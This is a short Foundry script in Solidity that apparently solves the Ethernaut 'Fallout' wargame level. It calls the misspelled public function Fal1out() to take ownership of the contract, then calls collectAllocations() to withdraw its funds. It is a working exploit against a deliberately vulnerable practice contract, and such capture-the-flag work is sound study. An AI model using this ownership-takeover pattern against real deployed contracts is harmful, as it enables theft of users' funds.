// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";

interface IFallout {
    function Fal1out() external payable;
    function collectAllocations() external;
}

contract FalloutSolve is Script {
    function run(address instance) external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        IFallout level = IFallout(instance);

        vm.startBroadcast(pk);
        level.Fal1out{value: 0.0001 ether}();
        level.collectAllocations();
        vm.stopBroadcast();
    }
}